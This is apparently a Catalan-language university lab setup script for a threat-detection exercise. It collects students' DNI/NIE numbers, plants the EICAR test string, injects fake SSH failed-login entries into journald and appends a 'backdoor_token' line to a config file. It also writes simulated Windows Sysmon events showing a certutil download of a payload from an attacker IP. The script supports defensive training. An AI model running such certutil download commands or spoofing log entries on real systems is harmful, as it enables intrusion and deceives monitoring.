#!/usr/bin/env bash
# Lab 11 - Detecció d'Amenaces (FIB)
# Preparació de l'entorn de pràctiques.
#
# Ús (des del repo clonat):
#   cd ~/github-da/lab11
#   sudo bash lab11_preparar_entorn.sh
#   cd ~/lab11
#
# Et demanarà el DNI/NIE de cada membre del grup per identificar-vos.
set -euo pipefail

# Resol l'usuari i el HOME reals encara que s'executi amb sudo.
if [[ "$EUID" -eq 0 && -n "${SUDO_USER:-}" ]]; then
  RUSER="$SUDO_USER"
  RHOME="$(getent passwd "$SUDO_USER" | cut -d: -f6)"
else
  RUSER="$(id -un)"
  RHOME="$HOME"
fi

# Identificació dels membres. Valida DNI/NIE i en deriva un identificador curt.
_demana() {
  local in cos lletra num t="TRWAGMYFPDXBNJZSQVHLCKE"
  while true; do
    read -rp "  $1: " in
    in="${in^^}"; in="${in//[^0-9XYZA-Z]/}"
    lletra="${in: -1}"; cos="${in%?}"
    case "${cos:0:1}" in
      X) num="0${cos:1}";; Y) num="1${cos:1}";; Z) num="2${cos:1}";; *) num="$cos";;
    esac
    if [[ "$num" =~ ^[0-9]{8}$ ]] && [[ "${t:$((10#$num % 23)):1}" == "$lletra" ]]; then
      printf -v _d '%04d' $(( 10#$num % 10000 )); return 0
    fi
    echo "  DNI/NIE no vàlid (comprova el número i la lletra). Torna-ho a provar."
  done
}

echo "== Identificació del grup =="
_demana "DNI/NIE del membre 1"; D1_RAW="$_d"
_demana "DNI/NIE del membre 2"; D2_RAW="$_d"

D1=$((10#$D1_RAW)); D2=$((10#$D2_RAW))
_o=$(( (D1 + D2) % 254 + 1 ))
_s="${LAB11_K:-$(date +%u)}"; _k=$(( (_s / 2) % 2 ))
_r=(198.51.100 203.0.113); _q=(invoice payload)
_ip="${_r[$_k]}.${_o}"; _tk="${D1_RAW}_${D2_RAW}"; _f="${_q[$_k]}_${_tk}.com"

WORK="${WORK:-$RHOME/lab11}"          # workspace del grup (evidència Windows)
WATCH="${WATCH:-$RHOME/lab7/watch}"   # directori ja vigilat (FIM realtime + YARA, Lab 7)
CONF="${WATCH}/nimbuspay_${_tk}.conf"
WINOUT="${WORK}/fin-ws-07_events.json"

mkdir -p "$WORK" "$WATCH"

echo "[*] Preparant l'entorn del Lab 11 (pot trigar 1-2 min)..."

# --- Activitat 1: intents d'autenticació (van al journald, que és el que mira Wazuh) ---
_u=(root admin deploy oracle postgres backup ubuntu svc_api)
for i in $(seq 1 10); do
  logger -p authpriv.info -t sshd "Failed password for ${_u[$((RANDOM % ${#_u[@]}))]} from $_ip port $((50000 + i)) ssh2"
  sleep 1
done
sleep 30

# --- Activitat 2: fitxer al directori vigilat (EICAR pur, a l'offset 0) ---
_e1='X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR'
_e2='-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*'
printf '%s' "${_e1}${_e2}" > "${WATCH}/${_f}"
sleep 30

# --- Activitat 3: fitxer de config creat i després modificat ---
echo "service=nimbuspay-api" > "$CONF"
sleep 5
echo "backdoor_token=${_tk}" >> "$CONF"
sleep 5

# --- Evidència Windows (host fin-ws-07), per a lectura forense ---
_h="275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
_now="$(date -u '+%Y-%m-%dT%H:%M:%S')"
cat > "$WINOUT" <<EOF
[
  {"@timestamp":"${_now}.511Z","host":"fin-ws-07","channel":"Security","provider":"Microsoft-Windows-Security-Auditing","EventID":4625,"data":{"TargetUserName":"administrador","IpAddress":"${_ip}","LogonType":3,"Status":"0xC000006D","SubStatus":"0xC0000064"}},
  {"@timestamp":"${_now}.733Z","host":"fin-ws-07","channel":"Security","provider":"Microsoft-Windows-Security-Auditing","EventID":4625,"data":{"TargetUserName":"administrador","IpAddress":"${_ip}","LogonType":3,"Status":"0xC000006D","SubStatus":"0xC000006A"}},
  {"@timestamp":"${_now}.901Z","host":"fin-ws-07","channel":"Security","provider":"Microsoft-Windows-Security-Auditing","EventID":4625,"data":{"TargetUserName":"backup","IpAddress":"${_ip}","LogonType":3,"Status":"0xC000006D","SubStatus":"0xC0000064"}},
  {"@timestamp":"${_now}.145Z","host":"fin-ws-07","channel":"Security","provider":"Microsoft-Windows-Security-Auditing","EventID":4624,"data":{"TargetUserName":"administrador","IpAddress":"${_ip}","LogonType":3,"AuthenticationPackageName":"NTLM"}},
  {"@timestamp":"${_now}.402Z","host":"fin-ws-07","channel":"Microsoft-Windows-Sysmon/Operational","provider":"Microsoft-Windows-Sysmon","EventID":11,"data":{"Image":"C:\\\\Windows\\\\System32\\\\certutil.exe","TargetFilename":"C:\\\\Users\\\\administrador\\\\Downloads\\\\${_f}"}},
  {"@timestamp":"${_now}.550Z","host":"fin-ws-07","channel":"Microsoft-Windows-Sysmon/Operational","provider":"Microsoft-Windows-Sysmon","EventID":1,"data":{"Image":"C:\\\\Windows\\\\System32\\\\certutil.exe","CommandLine":"certutil.exe -urlcache -split -f http://${_ip}/${_f} ${_f}","User":"FIN-WS-07\\\\administrador","Hashes":"SHA256=${_h}"}}
]
EOF

# Si hem corregut com a root (sudo), torna la propietat a l'estudiant.
if [[ "$EUID" -eq 0 && -n "${SUDO_USER:-}" ]]; then
  chown "$RUSER":"$RUSER" "$WINOUT" "${WATCH}/${_f}" "$CONF" 2>/dev/null || true
fi

cd "$WORK" 2>/dev/null || true
echo "[*] Entorn preparat. El teu directori de treball és: $WORK"
echo "    (fes 'cd ~/lab11' per començar)"
